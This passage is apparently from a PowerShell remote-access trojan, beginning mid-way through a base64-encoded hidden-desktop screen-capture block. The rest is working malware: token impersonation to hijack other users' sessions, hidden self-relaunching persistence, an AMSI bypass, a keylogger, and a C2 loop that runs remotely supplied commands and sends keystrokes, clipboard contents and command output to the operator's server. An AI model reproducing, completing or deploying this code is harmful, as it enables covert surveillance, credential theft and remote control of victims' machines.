IChkID09IEludFB0ci5aZXJvKSByZXR1cm4gbnVsbDsKICAgICAgICBib29sIGNsb3NlSXQgPSBkZXNrID09IEludFB0ci5aZXJv
OwogICAgICAgIGJ5dGVbXSByZXMgPSBudWxsOwogICAgICAgIHZhciB0aCA9IG5ldyBUaHJlYWQoKCkgPT4gewogICAgICAgICAg
ICBpZiAoIVNldFRocmVhZERlc2t0b3AoZCkpIHJldHVybjsKICAgICAgICAgICAgaW50IHN3ID0gR2V0U3lzdGVtTWV0cmljcygw
KSwgc2ggPSBHZXRTeXN0ZW1NZXRyaWNzKDEpOwogICAgICAgICAgICBpZiAoc3cgPCAxIHx8IHNoIDwgMSkgcmV0dXJuOwogICAg
ICAgICAgICB1c2luZyAodmFyIGJtcCA9IG5ldyBCaXRtYXAoc3csIHNoLCBQaXhlbEZvcm1hdC5Gb3JtYXQyNGJwcFJnYikpCiAg
ICAgICAgICAgIHVzaW5nICh2YXIgZyA9IEdyYXBoaWNzLkZyb21JbWFnZShibXApKSB7CiAgICAgICAgICAgICAgICBnLkNsZWFy
KENvbG9yLkZyb21BcmdiKDI0LCAyNCwgMjgpKTsKICAgICAgICAgICAgICAgIHZhciB3aW5zID0gbmV3IExpc3Q8SW50UHRyPigp
OwogICAgICAgICAgICAgICAgRW51bURlc2t0b3BXaW5kb3dzKGQsIChodywgbCkgPT4gewogICAgICAgICAgICAgICAgICAgIFJF
Q1QgcjsKICAgICAgICAgICAgICAgICAgICBpZiAoSXNXaW5kb3dWaXNpYmxlKGh3KSAmJiBHZXRXaW5kb3dSZWN0KGh3LCBvdXQg
cikgJiYgci5SaWdodCAtIHIuTGVmdCA+IDIwICYmIHIuQm90dG9tIC0gci5Ub3AgPiAyMCkgd2lucy5BZGQoaHcpOwogICAgICAg
ICAgICAgICAgICAgIHJldHVybiB0cnVlOwogICAgICAgICAgICAgICAgfSwgSW50UHRyLlplcm8pOwogICAgICAgICAgICAgICAg
d2lucy5SZXZlcnNlKCk7CiAgICAgICAgICAgICAgICBmb3JlYWNoIChJbnRQdHIgaHcgaW4gd2lucykgewogICAgICAgICAgICAg
ICAgICAgIFJFQ1QgcjsgaWYgKCFHZXRXaW5kb3dSZWN0KGh3LCBvdXQgcikpIGNvbnRpbnVlOwogICAgICAgICAgICAgICAgICAg
IGludCBydyA9IHIuUmlnaHQgLSByLkxlZnQsIHJoID0gci5Cb3R0b20gLSByLlRvcDsKICAgICAgICAgICAgICAgICAgICB1c2lu
ZyAodmFyIHdiID0gR3JhYihodywgcncsIHJoKSkgewogICAgICAgICAgICAgICAgICAgICAgICBpZiAod2IgIT0gbnVsbCkgZy5E
cmF3SW1hZ2Uod2IsIHIuTGVmdCwgci5Ub3AsIHJ3LCByaCk7CiAgICAgICAgICAgICAgICAgICAgfQogICAgICAgICAgICAgICAg
fQogICAgICAgICAgICAgICAgdXNpbmcgKHZhciBtcyA9IG5ldyBNZW1vcnlTdHJlYW0oKSkgeyBibXAuU2F2ZShtcywgSW1hZ2VG
b3JtYXQuSnBlZyk7IHJlcyA9IG1zLlRvQXJyYXkoKTsgfQogICAgICAgICAgICB9CiAgICAgICAgfSk7CiAgICAgICAgdGguU2V0
QXBhcnRtZW50U3RhdGUoQXBhcnRtZW50U3RhdGUuU1RBKTsKICAgICAgICB0aC5TdGFydCgpOyB0aC5Kb2luKDYwMDApOwogICAg
ICAgIGlmIChjbG9zZUl0KSBDbG9zZURlc2t0b3AoZCk7CiAgICAgICAgcmV0dXJuIHJlczsKICAgIH0KfQ==
'@ -replace '\s','')))

function Ensure-Hvnc {
    if (-not $script:HvncReady) {
        Add-Type -TypeDefinition $hvncCode -ReferencedAssemblies 'System.Drawing'
        $script:HvncReady = $true
    }
}

function HVNC-Start([string]$Command = 'notepad.exe') {
    Ensure-Hvnc
    $p = [Hvnc]::Launch($Command)
    "HVNC pid: $p (command: $Command)"
}

function HVNC-Shot {
    Ensure-Hvnc
    $b = [Hvnc]::Shot()
    if (-not $b) { return 'HVNC desktop not running' }
    Send-Bytes 'hvnc.jpg' $b
}
# ponytail: Enumerate walks every process; one token query per session would be
# enough, but GetProcesses is the cheap correct answer on a single box.
$sessCode = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(@'
dXNpbmcgU3lzdGVtOwp1c2luZyBTeXN0ZW0uQ29sbGVjdGlvbnMuR2VuZXJpYzsKdXNpbmcgU3lz
dGVtLkRpYWdub3N0aWNzOwp1c2luZyBTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXM7CnVz
aW5nIFN5c3RlbS5TZWN1cml0eS5QcmluY2lwYWw7CnVzaW5nIFN5c3RlbS5UZXh0OwoKcHVibGlj
IGNsYXNzIFNlc3Npb24gewogICAgW0RsbEltcG9ydCgiYWR2YXBpMzIuZGxsIiwgU2V0TGFzdEVy
cm9yID0gdHJ1ZSldCiAgICBzdGF0aWMgZXh0ZXJuIGJvb2wgT3BlblByb2Nlc3NUb2tlbihJbnRQ
dHIgaFByb2Nlc3MsIGludCBhY2Nlc3MsIG91dCBJbnRQdHIgdG9rZW4pOwogICAgW0RsbEltcG9y
dCgiYWR2YXBpMzIuZGxsIiwgU2V0TGFzdEVycm9yID0gdHJ1ZSldCiAgICBzdGF0aWMgZXh0ZXJu
IGJvb2wgRHVwbGljYXRlVG9rZW5FeChJbnRQdHIgZXhpc3RpbmcsIGludCBhY2Nlc3MsIEludFB0
ciBzZCwgaW50IGR1cFR5cGUsIGludCB0b2tUeXBlLCBvdXQgSW50UHRyIG5leHQpOwogICAgW0Rs
bEltcG9ydCgiYWR2YXBpMzIuZGxsIiwgU2V0TGFzdEVycm9yID0gdHJ1ZSldCiAgICBzdGF0aWMg
ZXh0ZXJuIGJvb2wgSW1wZXJzb25hdGVMb2dnZWRPblVzZXIoSW50UHRyIHRva2VuKTsKICAgIFtE
bGxJbXBvcnQoImFkdmFwaTMyLmRsbCIsIFNldExhc3RFcnJvciA9IHRydWUpXQogICAgc3RhdGlj
IGV4dGVybiBib29sIFJldmVydFRvU2VsZigpOwogICAgW0RsbEltcG9ydCgia2VybmVsMzIuZGxs
IildCiAgICBzdGF0aWMgZXh0ZXJuIGJvb2wgUHJvY2Vzc0lkVG9TZXNzaW9uSWQodWludCBwaWQs
IG91dCB1aW50IHNpZCk7CiAgICBbRGxsSW1wb3J0KCJrZXJuZWwzMi5kbGwiKV0KICAgIHN0YXRp
YyBleHRlcm4gdWludCBXVFNHZXRBY3RpdmVDb25zb2xlU2Vzc2lvbklkKCk7CiAgICBbRGxsSW1w
b3J0KCJrZXJuZWwzMi5kbGwiKV0KICAgIHN0YXRpYyBleHRlcm4gYm9vbCBDbG9zZUhhbmRsZShJ
bnRQdHIgaGFuZGxlKTsKCiAgICBjb25zdCBpbnQgVE9LRU5fUVVFUlkgPSAweDAwMDg7CiAgICBj
b25zdCBpbnQgVE9LRU5fRFVQTElDQVRFID0gMHgwMDAyOwogICAgY29uc3QgaW50IFRPS0VOX0lN
UEVSU09OQVRFID0gMHgwMDA0OwogICAgLy8gSW1wZXJzb25hdGVMb2dnZWRPblVzZXIgcmVmdXNl
cyBhIHRva2VuIG9wZW5lZCB3aXRoIFFVRVJZfERVUExJQ0FURSBvbmx5OgogICAgLy8gaXQgbmVl
ZHMgVE9LRU5fSU1QRVJTT05BVEUgb24gdGhlIHNvdXJjZSwgZWxzZSBFUlJPUl9BQ0NFU1NfREVO
SUVEICg1KS4KICAgIGNvbnN0IGludCBUT0tFTl9BQ0NFU1MgPSBUT0tFTl9RVUVSWSB8IFRPS0VO
X0RVUExJQ0FURSB8IFRPS0VOX0lNUEVSU09OQVRFOwogICAgY29uc3QgaW50IFRva2VuUHJpbWFy
eSA9IDE7CgogICAgc3RhdGljIHVpbnQgaGlqYWNrZWQ7CiAgICBzdGF0aWMgc3RyaW5nIGhpamFj
a1VzZXI7CgogICAgc3RhdGljIHN0cmluZyBTaWQoSW50UHRyIHRva2VuKSB7CiAgICAgICAgdXNp
bmcgKFdpbmRvd3NJZGVudGl0eSBpZCA9IG5ldyBXaW5kb3dzSWRlbnRpdHkodG9rZW4pKQogICAg
ICAgICAgICByZXR1cm4gaWQuVXNlciA9PSBudWxsID8gIj8iIDogaWQuVXNlci5WYWx1ZTsKICAg
IH0KCiAgICBwdWJsaWMgc3RhdGljIHN0cmluZyBFbnVtZXJhdGUoKSB7CiAgICAgICAgU3RyaW5n
QnVpbGRlciBzYiA9IG5ldyBTdHJpbmdCdWlsZGVyKCk7CiAgICAgICAgSGFzaFNldDx1aW50PiBk
b25lID0gbmV3IEhhc2hTZXQ8dWludD4oKTsKICAgICAgICBmb3JlYWNoIChQcm9jZXNzIHAgaW4g
UHJvY2Vzcy5HZXRQcm9jZXNzZXMoKSkgewogICAgICAgICAgICB1aW50IHNpZDsKICAgICAgICAg
ICAgaWYgKCFQcm9jZXNzSWRUb1Nlc3Npb25JZCgodWludClwLklkLCBvdXQgc2lkKSB8fCBkb25l
LkNvbnRhaW5zKHNpZCkpIGNvbnRpbnVlOwogICAgICAgICAgICBJbnRQdHIgdDsKICAgICAgICAg
ICAgdHJ5IHsKICAgICAgICAgICAgICAgIGlmICghT3BlblByb2Nlc3NUb2tlbihwLkhhbmRsZSwg
VE9LRU5fQUNDRVNTLCBvdXQgdCkpIGNvbnRpbnVlOwogICAgICAgICAgICAgICAgc3RyaW5nIHVz
ZXIgPSBTaWQodCk7CiAgICAgICAgICAgICAgICBDbG9zZUhhbmRsZSh0KTsKICAgICAgICAgICAg
ICAgIGlmICh1c2VyID09ICI/IikgY29udGludWU7CiAgICAgICAgICAgICAgICBzYi5BcHBlbmQo
InNlc3Npb24gIikuQXBwZW5kKHNpZCkuQXBwZW5kKCIgdXNlciAiKS5BcHBlbmRMaW5lKHVzZXIp
OwogICAgICAgICAgICAgICAgZG9uZS5BZGQoc2lkKTsKICAgICAgICAgICAgfSBjYXRjaCB7IGNv
bnRpbnVlOyB9CiAgICAgICAgfQogICAgICAgIHNiLkFwcGVuZCgiYWN0aXZlICIpLkFwcGVuZExp
bmUoV1RTR2V0QWN0aXZlQ29uc29sZVNlc3Npb25JZCgpLlRvU3RyaW5nKCkpOwogICAgICAgIHNi
LkFwcGVuZExpbmUoaGlqYWNrZWQgPT0gMAogICAgICAgICAgICA/ICJoaWphY2s6IG5vbmUiCiAg
ICAgICAgICAgIDogImhpamFjazogc2Vzc2lvbiAiICsgaGlqYWNrZWQgKyAiIGFzICIgKyBoaWph
Y2tVc2VyKTsKICAgICAgICByZXR1cm4gc2IuVG9TdHJpbmcoKTsKICAgIH0KCiAgICBwdWJsaWMg
c3RhdGljIHN0cmluZyBIaWphY2soaW50IHBpZCkgewogICAgICAgIFByb2Nlc3MgcDsKICAgICAg
ICB0cnkgeyBwID0gUHJvY2Vzcy5HZXRQcm9jZXNzQnlJZChwaWQpOyB9IGNhdGNoIHsgcmV0dXJu
ICJub2xpc3QgIiArIHBpZDsgfQogICAgICAgIHVpbnQgc2lkOwogICAgICAgIFByb2Nlc3NJZFRv
U2Vzc2lvbklkKCh1aW50KXBpZCwgb3V0IHNpZCk7CiAgICAgICAgSW50UHRyIGg7CiAgICAgICAg
dHJ5IHsgaCA9IHAuSGFuZGxlOyB9IGNhdGNoIHsgcmV0dXJuICJvcGVuZmFpbCAiICsgcGlkOyB9
CiAgICAgICAgSW50UHRyIHNyYywgZHVwOwogICAgICAgIGlmICghT3BlblByb2Nlc3NUb2tlbiho
LCBUT0tFTl9BQ0NFU1MsIG91dCBzcmMpKQogICAgICAgICAgICByZXR1cm4gIm9wZW5mYWlsICIg
KyBNYXJzaGFsLkdldExhc3RXaW4zMkVycm9yKCk7CiAgICAgICAgaWYgKCFEdXBsaWNhdGVUb2tl
bkV4KHNyYywgVE9LRU5fQUNDRVNTLCBJbnRQdHIuWmVybywgMiwgVG9rZW5QcmltYXJ5LCBvdXQg
ZHVwKSkKICAgICAgICAgICAgcmV0dXJuICJkdXBmYWlsICIgKyBNYXJzaGFsLkdldExhc3RXaW4z
MkVycm9yKCk7CiAgICAgICAgaWYgKCFJbXBlcnNvbmF0ZUxvZ2dlZE9uVXNlcihkdXApKQogICAg
ICAgICAgICByZXR1cm4gImltcGZhaWwgIiArIE1hcnNoYWwuR2V0TGFzdFdpbjMyRXJyb3IoKTsK
ICAgICAgICBoaWphY2tlZCA9IHNpZDsKICAgICAgICBoaWphY2tVc2VyID0gU2lkKGR1cCk7CiAg
ICAgICAgQ2xvc2VIYW5kbGUoc3JjKTsKICAgICAgICByZXR1cm4gImhpamFja2VkIHNlc3Npb24g
IiArIHNpZCArICIgYXMgIiArIGhpamFja1VzZXI7CiAgICB9CgogICAgcHVibGljIHN0YXRpYyBz
dHJpbmcgVW5oaWphY2soKSB7CiAgICAgICAgaWYgKGhpamFja2VkID09IDApIHJldHVybiAibm90
aGluZyB0byByZXZlcnQiOwogICAgICAgIGhpamFja2VkID0gMDsKICAgICAgICBoaWphY2tVc2Vy
ID0gbnVsbDsKICAgICAgICByZXR1cm4gUmV2ZXJ0VG9TZWxmKCkgPyAicmV2ZXJ0ZWQiIDogInJl
dmVydGZhaWwiOwogICAgfQp9
'@.Replace("`r", '').Replace("`n", '')))

function Ensure-Session {
    if (-not $script:SessReady) {
        Add-Type -TypeDefinition $sessCode
        $script:SessReady = $true
    }
}

function Get-Sessions {
    Ensure-Session
    [Session]::Enumerate()
}

# ponytail: $ProcessId defaults to this agent's own process so the panel button needs
# no argument; pass a PID explicitly to hijack a different session.
function Hijack-Session([int]$ProcessId = 0) {
    Ensure-Session
    if (-not $ProcessId) { $ProcessId = [Diagnostics.Process]::GetCurrentProcess().Id }
    [Session]::Hijack($ProcessId)
}

function Unhijack-Session {
    Ensure-Session
    [Session]::Unhijack()
}


if ($Watch) {
    try { Restore-Scatter } catch {}
    try {
        $wt = Get-WmiObject -Namespace 'root\cimv2' -Class __IntervalTimerInstruction -Filter "TimerId='RuntimeTimer'" -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($wt) { $wt.IntervalBetweenEvents = [uint32](55000 + (Get-Random -Maximum 10000)); $wt.Put() | Out-Null }
    } catch {}
    $me = [IO.Path]::GetFileName($PSCommandPath)
    $running = Get-CimInstance Win32_Process | Where-Object {
        $_.CommandLine -like "*$me*" -and $_.CommandLine -notlike '*-Watch*'
    }
    if (-not $running) {
        $exe = [Diagnostics.Process]::GetCurrentProcess().MainModule.FileName
        Start-Process $exe -WindowStyle Hidden -ArgumentList @(
            '-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-Sta', '-File', "`"$PSCommandPath`""
        )
    }
    exit
}

if (-not $Once) {
    if ($script:diag) { Set-Content -LiteralPath $script:diag -Value "start Once=$Once" }
    Install-Persist
    Log-Diag "after Install-Persist"
    if ($Admin) { exit }
    try { Add-Type -TypeDefinition $amsiCode } catch {}
    Log-Diag "after amsi-type"
    try { [Guard]::Bypass() } catch {}
    Log-Diag "after amsi-bypass"
    try { Add-Type -TypeDefinition $keyCode; $script:HasKey = $true } catch { $script:HasKey = $false }
    Log-Diag "after key HasKey=$script:HasKey"
    try { Send-Info; Log-Diag "sendinfo ok" } catch { Log-Diag "sendinfo ERR: $($_.Exception.Message)" }
    Log-Diag "after sendinfo"
} else {
    $script:HasKey = $false
}

$iter = 0
$keybuf = ''
$script:fails = 0
$script:pollEvery = 10
Log-Diag "pre-loop HasKey=$script:HasKey"
do {
    $iter++
    Log-Diag "iter=$iter pollEvery=$script:pollEvery fails=$script:fails"
    if ($script:HasKey) { try { $keybuf += [Key]::Poll() } catch {} }

    if ($Once -or ($iter % $script:pollEvery -eq 1)) {
        try {
            $r = Invoke-RestMethod -Uri (Add-Tok "$C2/poll?id=$idQ") -TimeoutSec 8 -UserAgent $ua -Headers $script:hdr
            $script:fails = 0; $script:pollEvery = 10
            $cid = [int]$r.cid
            if ($r.cmd) {
                try { $out = & ([scriptblock]::Create([string]$r.cmd)) 2>&1 | Out-String } catch { $out = ($_ | Out-String) }
                Send-Text "/out?id=$idQ&cid=$cid" ([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("$out")))
            }
        } catch {
            $script:fails++
            $script:pollEvery = [int](10 * [Math]::Pow(2, [Math]::Min($script:fails, 4)))
            if ($urls.Count -gt 1) { $ci = ($ci + 1) % $urls.Count; $script:C2 = $urls[$ci] }
        }
        if ($keybuf) {
            try {
                Send-Text "/keys?id=$idQ" ([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($keybuf)))
                $keybuf = ''
            } catch {}
        }
        if (-not $Once) {
            try {
                $c = Get-Clipboard -Raw -ErrorAction SilentlyContinue
                if ($c -and $c -ne $script:lastClip) {
                    $script:lastClip = $c
                    Send-Text "/clip?id=$idQ" ([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes([string]$c)))
                }
            } catch {}
        }
    }
    if (-not $Once) { Start-Sleep -Milliseconds (100 + (Get-Random -Maximum 220)) }
} while (-not $Once)
